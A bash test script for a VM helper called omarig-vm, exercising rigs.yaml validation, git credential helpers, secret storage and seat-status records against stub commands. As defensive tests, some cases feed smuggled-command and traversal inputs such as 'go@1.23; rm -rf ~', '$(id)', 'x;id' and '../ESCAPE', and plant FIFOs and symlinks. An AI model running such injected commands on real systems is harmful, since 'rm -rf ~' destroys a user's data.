#!/usr/bin/env bash
# Test of the VM-side helper vm/omarig-vm without a VM: runs it with a sandbox HOME
# and stubs for rig and mise that only record their calls. Covers rigs.yaml
# validation (tools, repos), the example team, local repos and tool installation.
#
#   tests/vm-helper.sh        all cases
#   tests/vm-helper.sh -v     also print each run's output
# shellcheck disable=SC2016 # for the whole file: stub bodies expand when the stub runs
set -uo pipefail

REPO_ROOT=$(cd "$(dirname "$0")/.." && pwd -P)
VERBOSE=0
[ "${1:-}" = -v ] && VERBOSE=1
PASS=0 FAIL=0

python3 -c 'import yaml' 2>/dev/null || { echo "vm-helper test: PyYAML missing, skipped"; exit 0; }

WORK=$(mktemp -d)
trap 'rm -rf "$WORK"' EXIT
# Same layout as in the VM: the helper with the example team next to it.
mkdir -p "$WORK/opt" "$WORK/bin" "$WORK/home"
# The host's git config files, taken before the export below changes XDG_CONFIG_HOME
# (OMARIG-95): the last case checks that none was created, changed or left locked.
HOST_GIT_FILES=("${XDG_CONFIG_HOME:-$HOME/.config}/git/config" "$HOME/.gitconfig")
[ -n "${GIT_CONFIG_GLOBAL:-}" ] && HOST_GIT_FILES+=("$GIT_CONFIG_GLOBAL")
# Prints each host git config file's cksum or "missing", and a line for its .lock if there is one.
host_git_state() {
  local f
  for f in "${HOST_GIT_FILES[@]}"; do
    if [ -e "$f" ]; then cksum <"$f"; else echo missing; fi
    if [ -e "$f.lock" ]; then echo "lock $f.lock"; fi
  done
}
HOST_GIT_BEFORE=$(host_git_state)
# Every git call of this suite reads and writes the sandbox's config, never the host's
# (~/.config/git/config, ~/.gitconfig): the cases' global config is the sandbox HOME's.
export XDG_CONFIG_HOME="$WORK/xdg" GIT_CONFIG_GLOBAL="$WORK/home/.gitconfig" GIT_CONFIG_NOSYSTEM=1
cp "$REPO_ROOT/vm/omarig-vm" "$WORK/opt/"
cp -R "$REPO_ROOT/templates/team-rigs" "$WORK/opt/example"
CALLS="$WORK/calls"
# Writes a fake command into the test PATH.
stub() { printf '#!/bin/sh\n%s\n' "$2" >"$WORK/bin/$1"; chmod +x "$WORK/bin/$1"; }
stub rig "echo \"rig \$*\" >> '$CALLS'
[ \"\$1 \$2\" = 'ps --json' ] && echo '[{\"name\":\"kernel\",\"status\":\"running\"}]'
exit 0"
stub mise "echo \"mise \$*\" >> '$CALLS'"
OUT="$WORK/out"

# h <args…>: run the helper; output in $OUT, calls in $CALLS
h() {
  : >"$CALLS"
  HOME="$WORK/home" PATH="${HPATH:-$WORK/bin:/usr/bin:/bin}" ${HTIMEOUT:+timeout "$HTIMEOUT"} \
    python3 -I "$WORK/opt/omarig-vm" "$@" >"$OUT" 2>&1
  echo "exit=$?" >>"$OUT"
  [ "$VERBOSE" = 1 ] && { echo "--- omarig-vm $*"; cat "$OUT" "$CALLS"; }
  return 0
}
# Passes if the output (or the given file) matches the pattern.
expect() {
  if grep -qE -- "$2" "${3:-$OUT}"; then PASS=$((PASS + 1)); printf '  ok    %s\n' "$1"
  else FAIL=$((FAIL + 1)); printf '  FAIL  %s (no match for /%s/)\n' "$1" "$2"; fi
}
# Passes if the output (or the given file) doesn't match the pattern.
expect_not() {
  if grep -qE -- "$2" "${3:-$OUT}"; then FAIL=$((FAIL + 1)); printf '  FAIL  %s (unexpected /%s/)\n' "$1" "$2"
  else PASS=$((PASS + 1)); printf '  ok    %s\n' "$1"; fi
}
# Prints "sandboxed" if git reads no system config and only the sandbox's global one, else why not.
git_sandbox() {
  local out
  [ "${GIT_CONFIG_NOSYSTEM:-}" = 1 ] || { echo "GIT_CONFIG_NOSYSTEM is not 1"; return 0; }
  case ${GIT_CONFIG_GLOBAL:-} in "$WORK"/*) ;; *) echo "GIT_CONFIG_GLOBAL is outside \$WORK"; return 0 ;; esac
  case ${XDG_CONFIG_HOME:-} in "$WORK"/*) ;; *) echo "XDG_CONFIG_HOME is outside \$WORK"; return 0 ;; esac
  out=$(command git -C "$WORK" config --list --show-origin 2>&1 | grep -vF "file:$WORK/")
  [ -z "$out" ] || { echo "git reads ${out%%$'\n'*}"; return 0; }
  echo sandboxed
}
# old_cwds: the example's spec in ~/rigs as before the team home: every seat in ~/work/example-project.
old_cwds() {
  sed -i 's|cwd: "@seat"|cwd: "~/work/example-project"|' "$WORK/home/rigs/rigs/example-team/rig.yaml"
}
# team <rigs.yaml body>: a team rigs repo in ~/rigs with the example's spec (old cwds) and agents
team() {
  rm -rf "$WORK/home/rigs"
  cp -R "$REPO_ROOT/templates/team-rigs" "$WORK/home/rigs"
  old_cwds
  printf 'version: 1\n%s\nrigs:\n  - name: team-a\n    spec: rigs/example-team/rig.yaml\n' "$1" >"$WORK/home/rigs/rigs.yaml"
}

echo "Example team"
h rigs-up --example
expect "starts the example team" 'rig up .*example-team/rig.yaml --name example-team --yes' "$CALLS"
expect "project repo without url: empty local repo" 'no url in rigs.yaml, creating an empty local repo'
if [ -d "$WORK/home/work/projects/example-project/repo/.git" ]; then PASS=$((PASS + 1)); echo "  ok    local repo exists"
else FAIL=$((FAIL + 1)); echo "  FAIL  local repo exists"; fi
expect_not "no tools: mise is not called" 'mise use' "$CALLS"
h rigs-up --bogus
expect "unknown option rejected" 'usage: omarig-vm rigs-up \[--example\]'

echo "tools in rigs.yaml"
team $'tools:\n  - go@1.23.4\n  - rust@1.83.0'
h rigs-up
expect "tools installed with mise, in one call" '^mise use -g --yes go@1.23.4 rust@1.83.0$' "$CALLS"
expect "shims refreshed" '^mise reshim$' "$CALLS"
expect "tools come before the rigs" '^mise reshim$' <(sed -n "1,/^rig up/p" "$CALLS")
team $'tools:\n  - github:some-org/some-cli@v2.1.0'
h rigs-up
expect "backend without checksums: note" 'Note: github:some-org/some-cli@v2.1.0 comes from a backend without'
team $'tools:\n  - go'
h rigs-up
expect "missing version: stops with an example" 'must be <tool>@<version> with a fixed version'
expect_not "missing version: installs nothing" 'mise use' "$CALLS"
team $'tools:\n  - go@latest'
h rigs-up
expect "latest: stops and says how to list versions" 'needs a fixed version instead of `latest` \(list them: mise ls-remote go\)'
team $'tools:\n  - "go@1.23; rm -rf ~"'
h rigs-up
expect "shell characters rejected" 'must be <tool>@<version>'
expect_not "shell characters: nothing runs" '.' "$CALLS"

echo "rigs up: rigs omarig doesn't manage (OMARIG-56, A21)"
# rig ps answers with the kernel, the team's rig, the example's, one made in the VM and hostile names.
LONG=$(head -c 201 /dev/zero | tr '\0' a)
stub rig "echo \"rig \$*\" >> '$CALLS'
[ \"\$1 \$2\" = 'ps --json' ] && echo '[{\"name\":\"kernel\",\"status\":\"running\"},{\"name\":\"team-a\",\"status\":\"stopped\"},{\"name\":\"example-team\",\"status\":\"stopped\"},{\"name\":\"scratch-team\",\"status\":\"running\"},{\"name\":\"\$(id)\"},{\"name\":\"x\\\\u001b[2J\"},{\"name\":null},{\"rigName\":\"$LONG\"}]'
[ \"\$1\" = up ] && [ -n \"\${UP_FAILS:-}\" ] && exit 1
exit 0"
team ''
h rigs-up
expect "one unmanaged rig: the exact note" '^Note: rig scratch-team: omarig doesn'"'"'t manage it\. To move it into your team repo, ask Claude Code on your computer \(omarig skill\): "Move the rig scratch-team from my VM into my team rigs repo"$'
expect "one unmanaged rig: one note" '^1$' <(grep -c '^Note: rig ' "$OUT")
expect_not "kernel, the team's rig and the example's are not named" '^Note: rig (kernel|team-a|example-team):'
expect_not "a hostile or 201-character name is not printed" "id\)|$(printf '\033')|aaaa"
UP_FAILS=1 h rigs-up
expect "a failed start doesn't hide the note" '^Note: rig scratch-team:'
expect "and still fails" 'not fully started'
h rigs-up --example
expect_not "--example: no note" '^Note: rig '
stub rig "echo \"rig \$*\" >> '$CALLS'
[ \"\$1 \$2\" = 'ps --json' ] && echo '[{\"name\":\"kernel\",\"status\":\"running\"},{\"name\":\"team-a\",\"status\":\"running\"}]'
exit 0"
h rigs-up
expect_not "no unmanaged rig: no note" '^Note: rig '

echo "Robustness"
# rig ps without JSON (daemon starting, error text): a clear message, no traceback.
stub rig "echo \"rig \$*\" >> '$CALLS'; echo 'daemon not reachable'; exit 0"
team ''
h rigs-up
expect "rig ps without JSON: clear message" 'rig ps --json returned no JSON'
expect_not "rig ps without JSON: no traceback" 'Traceback'
stub rig "echo \"rig \$*\" >> '$CALLS'
[ \"\$1 \$2\" = 'ps --json' ] && echo '[{\"name\":\"kernel\",\"status\":\"running\"}]'
exit 0"
# The forges file is writable by agents: broken lines are skipped, not a crash of doctor.
stub gh "echo \"gh \$*\" >> '$CALLS'; echo machine-user"
mkdir -p "$WORK/home/.config/omarig"
printf 'github github.com\nbroken\ngithub a b c\ngitlab $(id)\n\n' >"$WORK/home/.config/omarig/forges"
h forge-status
expect "forge-status: valid line reported" '^gh github.com: machine-user$'
expect_not "forge-status: broken lines don't crash it" 'Traceback'
expect "forge-status: exits 0" '^exit=0$'
# A sign-in that can't read the account names the right; GitHub keeps its text.
stub glab "case \"\$1\" in api) exit 1;; esac; cat >/dev/null"
stub gh "case \"\$1\" in api) exit 1;; esac; cat >/dev/null"
printf 'gltest-0123456789abcdefghij\n' | h forge-login gitlab gitlab.com
expect "gitlab: the missing right is named" 'signed in, but glab cannot read the account on gitlab\.com\. The token needs the scope api \(classic\) or the resource User with permission Read \(fine-grained\); see docs/agent-identity.md#gitlab'
expect "gitlab: exits 1" '^exit=1$'
printf 'ghp_0123456789abcdefghij\n' | h forge-login github github.com
expect "github: the message is unchanged" 'signed in, but gh cannot read the account on github\.com\. Check the token.s permissions\.'
stub gh "echo \"gh \$*\" >> '$CALLS'; echo machine-user"
stub glab "case \"\$1\" in api) echo '{\"username\": \"machine-user\"}';; esac; cat >/dev/null"
printf 'gltest-0123456789abcdefghij\n' | h forge-login gitlab gitlab.com
expect "gitlab: signed in, names the own-account consequence" 'With your own account.s token the agents act as you, merging included\.'
expect_not "gitlab: the old rule is gone" 'must be the agents. own git account'

echo "git access per host: the way set up last wins (OMARIG-78)"
# gh and glab answer git's credential requests with their own token; anything else as before.
cat >"$WORK/bin/glab" <<'SH'
#!/bin/sh
case "$1 $2 $3" in "auth git-credential get") cat >/dev/null; printf 'username=oauth2\npassword=GLAB_TOKEN\n'; exit 0 ;; esac
case "$1" in api) echo '{"username": "machine-user"}' ;; esac
cat >/dev/null
SH
cat >"$WORK/bin/gh" <<SH
#!/bin/sh
case "\$1 \$2 \$3" in "auth git-credential get") cat >/dev/null; printf 'username=x-access-token\npassword=GH_TOKEN\n'; exit 0 ;; esac
echo "gh \$*" >> '$CALLS'; echo machine-user
SH
chmod +x "$WORK/bin/glab" "$WORK/bin/gh"
# vg <git args>: git as in the VM, without the system config and without prompting.
vg() { HOME="$WORK/home" GIT_CONFIG_NOSYSTEM=1 GIT_TERMINAL_PROMPT=0 PATH="$WORK/bin:/usr/bin:/bin" git "$@"; }
# token <host>: the password git takes for host.
token() { printf 'protocol=https\nhost=%s\n\n' "$1" | vg credential fill 2>/dev/null | sed -n 's/^password=//p'; }
rm -f "$WORK/home/.gitconfig"
printf 'https://agents-bot:%s@%s\n' STORE_GL gitlab.com STORE_GH github.com STORE_BB bb.example.org >"$WORK/home/.git-credentials"
# An install from before: git-token set the global helper store.
vg config --global credential.helper store
expect "before: the stored token for every host" '^STORE_GL$' <(token gitlab.com)
h git-access gitlab gitlab.com
expect "git-token, then git-setup gitlab: glab's token" '^GLAB_TOKEN$' <(token gitlab.com)
h git-access store gitlab.com
expect "git-setup gitlab, then git-token: the stored token (the 403 of OMARIG-78)" '^STORE_GL$' <(token gitlab.com)
h git-access gitlab gitlab.com
expect "and back: glab's token again" '^GLAB_TOKEN$' <(token gitlab.com)
expect "the host's helper entries not doubled" '^2$' <(vg config --global --get-all credential.https://gitlab.com.helper | wc -l | tr -d ' ')
h git-access store github.com
expect "github.com, git-token first: the stored token" '^STORE_GH$' <(token github.com)
h git-access github github.com
expect "github.com, then git-setup github: gh's token" '^GH_TOKEN$' <(token github.com)
expect "gh's helper starts in /" '^!cd / && gh auth git-credential$' <(vg config --global --get-all credential.https://github.com.helper)
h git-access store github.com
expect "github.com, then git-token again: the stored token" '^STORE_GH$' <(token github.com)
expect "another host keeps the global store (AC8)" '^STORE_BB$' <(token bb.example.org)
# Both URL forms (AC4): git@ and ssh:// go over HTTPS after git-setup; the stored token keeps the rewrites.
h git-access gitlab gitlab.com
for url in git@gitlab.com:grp/proj.git ssh://git@gitlab.com/grp/proj.git https://gitlab.com/grp/proj.git; do
  expect "token: $url goes over HTTPS" '^https://gitlab\.com/grp/proj\.git$' <(vg ls-remote --get-url "$url")
done
h git-access store gitlab.com
expect "git-token after git-setup: git@ URLs still over HTTPS, with the stored token" '^https://gitlab\.com/grp/proj\.git$' <(vg ls-remote --get-url git@gitlab.com:grp/proj.git)
expect "the rewrites not doubled" '^2$' <(vg config --global --get-all url.https://gitlab.com/.insteadOf | wc -l | tr -d ' ')
expect "another host's git@ URL keeps SSH (AC8)" '^git@bb\.example\.org:o/r\.git$' <(vg ls-remote --get-url git@bb.example.org:o/r.git)
h git-access ssh gitlab.com
expect "the VM's key (git-setup gitlab, n): git@ URLs over SSH" '^git@gitlab\.com:grp/proj\.git$' <(vg ls-remote --get-url git@gitlab.com:grp/proj.git)
expect "the VM's key: no helper of the host left" '^0$' <(vg config --global --get-all credential.https://gitlab.com.helper | wc -l | tr -d ' ')
h git-access github gitlab.example.com:8443
expect "a host with a port: its helper" 'gh auth git-credential$' <(vg config --global --get-all credential.https://gitlab.example.com:8443.helper)
expect "a host with a port: no rewrite" '^0$' <(vg config --global --list | grep -c 'gitlab\.example\.com:8443/\.insteadof')
cp "$WORK/home/.gitconfig" "$WORK/gitconfig.keep"
# -x, .x: the host starts with a letter or digit (A23); a port is 1-65535 (sec-itsec N2).
for args in 'store x;id' 'store' 'token gitlab.com' 'store -h' "store $(printf 'a.com\nb')" 'store -x' 'store .x' \
  'store x:99999' 'store x:0'; do
  # shellcheck disable=SC2086 # split on purpose
  h git-access $args
  expect "git-access '$args': the usage line" 'usage: omarig-vm git-access <github\|gitlab\|store\|ssh> <host>'
  expect_not "git-access '$args': no traceback" Traceback
  expect "git-access '$args': the config unchanged" '^same$' <(cmp -s "$WORK/home/.gitconfig" "$WORK/gitconfig.keep" && echo same)
done
h git-access --check
expect "git-access --check: exit 0, nothing else (the host's probe, review F2)" '^exit=0$'
if [ "$(wc -l <"$OUT")" = 1 ] && cmp -s "$WORK/home/.gitconfig" "$WORK/gitconfig.keep"; then
  PASS=$((PASS + 1)); echo "  ok    git-access --check: no output, the config unchanged"
else FAIL=$((FAIL + 1)); echo "  FAIL  git-access --check: no output, the config unchanged"; fi
h git-access --check github.com
expect "git-access --check with more: the usage line" 'usage: omarig-vm git-access'
# git-status: the hosts of the forge logins, the stored tokens, the helpers and the team's URLs.
printf 'RIGS_REPO_URL=git@github.com:my-org/rigs.git\n' >"$WORK/opt/vm.env"
mkdir -p "$WORK/home/rigs"
printf 'repos:\n  - name: a\n    url: https://github.com/Other-Org/a.git\n  - name: b\n    url: git@gitlab.com:grp/b.git\n  - url: git@git.example.net:x/y.git\n  - bad\n' >"$WORK/home/rigs/rigs.yaml"
h git-status
expect "git-status: github.com, the stored token, git@ over HTTPS" '^git github\.com github store https$'
expect "git-status: gitlab.com, the key for git@ URLs, HTTPS with the global stored token" '^git gitlab\.com gitlab store ssh$'
expect "git-status: another host's stored token" '^git bb\.example\.org - store ssh$'
expect "git-status: a team URL's host without access" '^git git\.example\.net - none ssh$'
expect "git-status: a GitHub server known by its helper" '^git gitlab\.example\.com:8443 github github ssh$'
expect "git-status: the team's GitHub repos" '^repo github\.com my-org/rigs$'
expect "git-status: the team's GitHub repos, rigs.yaml" '^repo github\.com Other-Org/a$'
expect "git-status: only lines of the two shapes" '^0$' <(grep -vcE '^(git [^ ]+ [a-z-]+ [a-z]+ (https|ssh)|repo github\.com [^ ]+|exit=0)$' "$OUT")
printf 'repos: [\n' >"$WORK/home/rigs/rigs.yaml"
h git-status
expect "git-status: a broken rigs.yaml, no traceback" '^exit=0$'
rm -rf "$WORK/home/rigs" "$WORK/opt/vm.env" "$WORK/home/.git-credentials"
# forge-login sets git up too (AC2), over HTTPS.
rm -f "$WORK/home/.gitconfig"
printf 'gltest-0123456789abcdefghij\n' | h forge-login gitlab gitlab.com
expect "forge-login gitlab: says git uses the token" '==> git in the VM uses this token for gitlab\.com \(also for git@gitlab\.com URLs\)'
expect "forge-login gitlab: glab with the HTTPS protocol" 'glab auth login --hostname gitlab\.com --git-protocol https --stdin'
expect "forge-login gitlab: git takes glab's token" '^GLAB_TOKEN$' <(token gitlab.com)
expect "forge-login gitlab: git@ URLs over HTTPS" '^https://gitlab\.com/g/p\.git$' <(vg ls-remote --get-url git@gitlab.com:g/p.git)
printf 'ghp_0123456789abcdefghij\n' | h forge-login github github.com
expect "forge-login github: gh with the HTTPS protocol" 'gh auth login --hostname github\.com --git-protocol https --with-token' "$CALLS"
expect "forge-login github: git takes gh's token" '^GH_TOKEN$' <(token github.com)
expect "forge-login github: ssh:// URLs over HTTPS" '^https://github\.com/o/r\.git$' <(vg ls-remote --get-url ssh://git@github.com/o/r.git)
rm -f "$WORK/home/.gitconfig" "$WORK/gitconfig.keep"
stub gh "echo \"gh \$*\" >> '$CALLS'; echo machine-user"
stub glab "case \"\$1\" in api) echo '{\"username\": \"machine-user\"}';; esac; cat >/dev/null"

echo "project-access is gone (OMARIG-62)"
stub glab "echo \"glab \$*\" >> '$CALLS'"
h project-access gitlab.com grp/proj
expect "project-access: no such subcommand any more" '^exit=2$'
expect_not "project-access: glab not called" glab "$CALLS"

echo "Secrets"
SEC="$WORK/home/.config/omarig/secrets"
V1='v4lue-0123456789!#$%&()*+,./:;<=>?@[\]^_`{|}~'
# mode <path>: the permission bits in octal (portable, unlike stat's flags)
mode() { python3 -c 'import os, sys; print(oct(os.stat(sys.argv[1]).st_mode & 0o777)[2:])' "$1"; }
printf '%s\n' "$V1" | h secret-set API_TOKEN
expect "set: says it's stored" '^stored API_TOKEN$'
expect "set: directory 0700" '^700$' <(mode "$SEC")
expect "set: file 0600" '^600$' <(mode "$SEC/API_TOKEN")
h secret-get API_TOKEN
printf '%s' "$V1" >"$WORK/want"; printf 'exit=0\n' >>"$WORK/want"
if cmp -s "$WORK/want" "$OUT"; then PASS=$((PASS + 1)); echo "  ok    get: exactly the stored value, no newline"
else FAIL=$((FAIL + 1)); echo "  FAIL  get: exactly the stored value, no newline"; fi
chmod 755 "$SEC"
printf 'second-value-0123\n' | h secret-set API_TOKEN
expect "set again: says it replaced the value" '^replaced API_TOKEN$'
expect "set again: the directory is 0700 again" '^700$' <(mode "$SEC")
h secret-get API_TOKEN
expect "set again: get returns the new value" '^second-value-0123exit=0$'
expect_not "set again: no temp file left" '\.new' <(ls -a "$SEC")
printf 'no-newline-value' | h secret-set OTHER_KEY
expect "a value without a trailing newline is taken" '^stored OTHER_KEY$'
h secret-list
expect "list: names, sorted" '^API_TOKEN$' <(head -n 1 "$OUT")
expect "list: second name" '^OTHER_KEY$' <(sed -n 2p "$OUT")
expect_not "list: never a value" 'second-value|no-newline'
touch "$SEC/not-a-name" "$SEC/.API_TOKEN.new"
h secret-list
expect_not "list: files that aren't names are left out" 'not-a-name|\.new'
rm -f "$SEC/not-a-name" "$SEC/.API_TOKEN.new"
for bad in 'short' 'has a space in it' "$(printf 'tab\there-0123')" 'umlaut-ä-0123456' "$(printf 'two\nlines-01234')"; do
  printf '%s\n' "$bad" | h secret-set BAD_VALUE
  expect "value refused, rule named: $(printf '%s' "$bad" | head -n1)" 'the value must be one line of 8 to 8192 printable ASCII'
done
expect_not "a refused value never appears in the message" 'lines-01234'
[ ! -e "$SEC/BAD_VALUE" ] && expect_not "a refused value isn't stored" . /dev/null
head -c 8193 /dev/zero | tr '\0' a | h secret-set LONG_VALUE
expect "value over 8192 characters refused" 'the value (is too long|must be)'
head -c 8192 /dev/zero | tr '\0' a | h secret-set LONG_VALUE
expect "value of exactly 8192 characters taken" '^stored LONG_VALUE$'
: | h secret-set EMPTY_VALUE
expect "empty value refused" 'the value must be'
for bad in 'lower' '1STARTS_WITH_DIGIT' '../ESCAPE' 'A;id' "A$(printf '%064d' 0)"; do
  printf 'value-0123456789\n' | h secret-set "$bad"
  expect "name refused: $bad" "a secret's name is A-Z, 0-9 and _"
done
expect_not "a refused name creates no file" '1STARTS|ESCAPE|lower' <(ls -a "$SEC")
h secret-remove OTHER_KEY
expect "remove: says so" '^removed OTHER_KEY$'
[ ! -e "$SEC/OTHER_KEY" ] && expect_not "remove: the file is gone" . /dev/null
h secret-remove OTHER_KEY
expect "remove a missing name: says missing and fails" '^missing OTHER_KEY$'
expect "remove a missing name: exit 1" '^exit=1$'
h secret-get OTHER_KEY
expect "get a missing name: names the fix" 'omarig secret set OTHER_KEY'

echo "secrets: in rigs.yaml"
team $'secrets:\n  - API_TOKEN\n  - JIRA_API_TOKEN'
h rigs-up
expect "rigs up: a missing secret names the fix" '^Note: secret JIRA_API_TOKEN is not set\. On the host: omarig secret set JIRA_API_TOKEN$'
expect_not "rigs up: a set secret isn't reported" 'secret API_TOKEN is not set'
expect "rigs up: carries on without the secret" 'rig up .*--name team-a --yes' "$CALLS"
h secret-check
expect "check: directory mode" '^dir 700$'
expect "check: file mode" '^file API_TOKEN 600$'
expect "check: declared but missing" '^missing JIRA_API_TOKEN$'
chmod 644 "$SEC/API_TOKEN"
h secret-check
expect "check: a wrong file mode is reported as it is" '^file API_TOKEN 644$'
chmod 000 "$SEC/API_TOKEN"
h secret-check
expect "check: mode 000 keeps three digits" '^file API_TOKEN 000$'
chmod 600 "$SEC/API_TOKEN"
team $'secrets:\n  - jira-token'
h rigs-up
expect "rigs.yaml: invalid secret name rejected" 'rigs.yaml: secrets: `jira-token` must be A-Z, 0-9 and _'
expect_not "rigs.yaml: invalid secret name: nothing runs" 'rig up' "$CALLS"
team $'secrets:\n  - API_TOKEN\n  - API_TOKEN'
h rigs-up
expect "rigs.yaml: duplicate secret name rejected" 'duplicate secret name: API_TOKEN'
team $'secrets: API_TOKEN'
h rigs-up
expect "rigs.yaml: secrets must be a list" '`secrets:` must be a list'
h secret-check
expect "check with an invalid rigs.yaml: fails" '^exit=1$'
rm -rf "$WORK/home/rigs"

echo "attach: the seat's status for herdr-app"
# A fake daemon answers the routes `rig ps` reads; the seat's activity comes from a file the
# fake attach changes right after it wrote half a sequence or half a UTF-8 character.
ATT="$WORK/attach"
mkdir -p "$ATT/bin"
cat >"$ATT/daemon.py" <<'EOF'
import http.server, json, sys
class Handler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        with open(sys.argv[1] + ".log", "a") as f:
            f.write(self.path + "\n")
        if self.path == "/api/ps":
            body = [{"name": "my-team", "rigId": "R1"}]
        elif self.path == "/api/rigs/R1/nodes":
            with open(sys.argv[1]) as f:
                state = f.read().strip()
            body = [{"canonicalSessionName": "dev@my-team", "runtime": "claude-code", "agentActivity": {"state": state}},
                    {"canonicalSessionName": "other@my-team", "runtime": "x;y", "agentActivity": {"state": "running"}}]
        else:
            self.send_response(404); self.end_headers(); return
        self.send_response(200); self.end_headers(); self.wfile.write(json.dumps(body).encode())
    def log_message(self, *args):
        pass
server = http.server.HTTPServer(("127.0.0.1", 0), Handler)
with open(sys.argv[2], "w") as f:
    f.write(str(server.server_port))
server.serve_forever()
EOF
echo running >"$ATT/state"
python3 "$ATT/daemon.py" "$ATT/state" "$ATT/port" &
DAEMON_PID=$!
for _ in 1 2 3 4 5 6 7 8 9 10; do [ -s "$ATT/port" ] && break; sleep 0.2; done
cat >"$ATT/bin/rig" <<EOF
#!/bin/sh
case "\$1 \$2" in
  "status --json") echo '{"daemon":{"port":'"\$(cat '$ATT/port')"'}}' ;;
  "terminal attach")
    printf 'hello '; sleep 0.8
    printf '\033[3'; echo idle >'$ATT/state'; sleep 0.8; printf '1mX'; sleep 0.8
    printf '\303'; echo needs_input >'$ATT/state'; sleep 0.8; printf '\251'
    echo unknown >'$ATT/state'; sleep 0.8
    echo " args: \$*"; exit 3 ;;
esac
EOF
chmod +x "$ATT/bin/rig"
# at <args…>: the helper's attach in a terminal (pty.spawn); its bytes as a Python literal in $OUT.
# ATT_BIN names another fake rig.
at() {
  HOME="$WORK/home" PATH="${ATT_BIN:-$ATT/bin}:/usr/bin:/bin" OMARIG_ATTACH_POLL=0.2 python3 -c \
    'import pty, sys; sys.exit(pty.spawn(sys.argv[1:]) >> 8)' \
    python3 -I "$WORK/opt/omarig-vm" attach "$@" </dev/null >"$ATT/raw" 2>&1
  echo "exit=$?" >>"$ATT/raw"
  python3 -c 'import sys; print(repr(open(sys.argv[1], "rb").read()))' "$ATT/raw" >"$OUT"
  [ "$VERBOSE" = 1 ] && { echo "--- omarig-vm attach $*"; cat "$OUT"; }
  return 0
}
at dev@my-team --read-only
expect "attach: rig terminal attach with the seat and --read-only" 'args: terminal attach dev@my-team --read-only'
expect "attach: working while the seat runs" 'hello \\x1b\]7501;state=working:app=claude-code\\x1b'
expect "attach: idle only after the cut sequence is complete" '\\x1b\[31mX\\x1b\]7501;state=idle:app=claude-code'
expect "attach: waiting only after the cut character is complete" '\\xc3\\xa9\\x1b\]7501;state=blocked:app=claude-code'
expect_not "attach: an unknown activity sends nothing" 'state=unknown'
expect "attach: the status is cleared at the end" '\\x1b\]7501;state=clear\\x1b.*exit=3'
expect_not "attach: no traceback" 'Traceback'
echo "herdr-app status per seat (OMARIG-96, A25)"
# herdr_team <lines>: team-a's entry in rigs.yaml gets the lines (seat_herdr_status and its entries).
herdr_team() { team ''; printf '%s\n' "$1" >>"$WORK/home/rigs/rigs.yaml"; }
REC="$WORK/home/.local/state/omarig/herdr-seats"
# refused <name> <lines> <pattern>: rigs up stops with the message and makes nothing
refused() {
  rm -rf "$REC"
  herdr_team "$2"
  h rigs-up
  expect "$1: refused, names the rig and the fix" "$3"
  expect_not "$1: nothing starts" 'rig up' "$CALLS"
  expect_not "$1: no record" . <(ls "$REC" 2>/dev/null)
}
refused "unknown seat" $'    seat_herdr_status:\n      nope.x: off' \
  '^omarig-vm: rigs\.yaml: rig team-a: seat_herdr_status has a key that is no seat of rigs/example-team/rig\.yaml; use <pod>\.<member> as the spec names them$'
refused "maybe" $'    seat_herdr_status:\n      dev.impl: maybe' 'rig team-a: seat_herdr_status: dev\.impl must be on or off$'
refused "1" $'    seat_herdr_status:\n      dev.impl: 1' 'rig team-a: seat_herdr_status: dev\.impl must be on or off$'
refused "a list" $'    seat_herdr_status:\n      dev.impl: [off]' 'rig team-a: seat_herdr_status: dev\.impl must be on or off$'
refused "not a map" '    seat_herdr_status: off' \
  'rig team-a: seat_herdr_status: must map <pod>\.<member> \(or default\) to on or off$'
SOUND="rig team-a: herdr-app can't mute sounds per seat: it plays them for every seat that shows a status, or for none\. Set the seat to off, or mute all sounds in herdr-app \(Settings > Alerts\)$"
refused "a sound key" $'    seat_herdr_status:\n      sound: off' "$SOUND"
refused "status and sound for a seat" $'    seat_herdr_status:\n      dev.impl: {status: on, sound: off}' "$SOUND"
# rec <name> <lines> <record>: rigs up writes the record (or none for -)
rec() {
  herdr_team "$2"
  h rigs-up
  expect "$1: rigs up runs" '^exit=0$'
  if [ "$3" = - ]; then expect_not "$1: no record" . <(ls "$REC" 2>/dev/null)
  else expect "$1: the record" "^$(printf '%s' "$3" | sed 's/[].[]/\\&/g')\$" "$REC/team-a.json"; fi
}
rm -rf "$REC"
rec "only the lead" $'    seat_herdr_status:\n      default: off\n      orch.lead: on' \
  '["dev-impl@team-a", "dev-review@team-a", "spec-req@team-a"]'
h rigs-up
expect "a second rigs up: the same record" '^\["dev-impl@team-a", "dev-review@team-a", "spec-req@team-a"\]$' "$REC/team-a.json"
expect_not "a second rigs up: no temp file left" . <(find "$REC" -name "*.new")
# planted <name> <make>: something an agent put at the record's path (sec-itsec S1); rigs up
# replaces it without opening it, within 10 s, and the rigs still start
planted() {
  rm -rf "$REC" && mkdir -p "$REC"
  (cd "$REC" && eval "$2")
  HTIMEOUT=10 h rigs-up
  expect "$1: rigs up runs" '^exit=0$'
  expect "$1: the rig starts" 'rig up' "$CALLS"
  local kind
  kind=$(python3 -c 'import os, stat, sys; print(stat.S_ISREG(os.lstat(sys.argv[1]).st_mode))' "$REC/team-a.json")
  expect "$1: a plain file now" '^True$' <(echo "$kind")
  # read only a plain file: a test that opened a FIFO would hang itself
  [ "$kind" = True ] && expect "$1: the record" '^\["dev-impl@team-a"\]$' "$REC/team-a.json"
  expect_not "$1: no note" "can't write"
  expect_not "$1: no traceback" Traceback
}
herdr_team $'    seat_herdr_status:\n      dev.impl: off'
planted "a FIFO at the record" 'mkfifo team-a.json'
planted "a FIFO at the old temp name" 'mkfifo team-a.json.new'
planted "an empty directory at the record" 'mkdir team-a.json'
planted "a link to a FIFO" 'mkfifo ../fifo && ln -s ../fifo team-a.json'
planted "a link to a directory" 'mkdir -p ../dir && ln -s ../dir team-a.json'
rm -rf "$REC" && mkdir -p "$REC/team-a.json/x"
HTIMEOUT=10 h rigs-up
expect "a full directory at the record: rigs up runs" '^exit=0$'
expect "a full directory at the record: the rig starts" 'rig up' "$CALLS"
expect "a full directory at the record: one note" \
  "^Note: team-a: can't write .*/herdr-seats/team-a\.json \(Directory not empty\); its seats report to herdr-app as before\.$"
expect_not "a full directory at the record: no temp file left" . <(find "$REC" -name "*.new")
expect_not "a full directory at the record: no traceback" Traceback
rm -rf "$REC" && mkdir -p "$(dirname "$REC")" && : >"$REC"
HTIMEOUT=10 h rigs-up
expect "a file at the folder: rigs up runs" '^exit=0$'
expect "a file at the folder: one note" "^Note: team-a: can't write .*/herdr-seats/team-a\.json \(.*\); its seats"
expect_not "a file at the folder: no traceback" Traceback
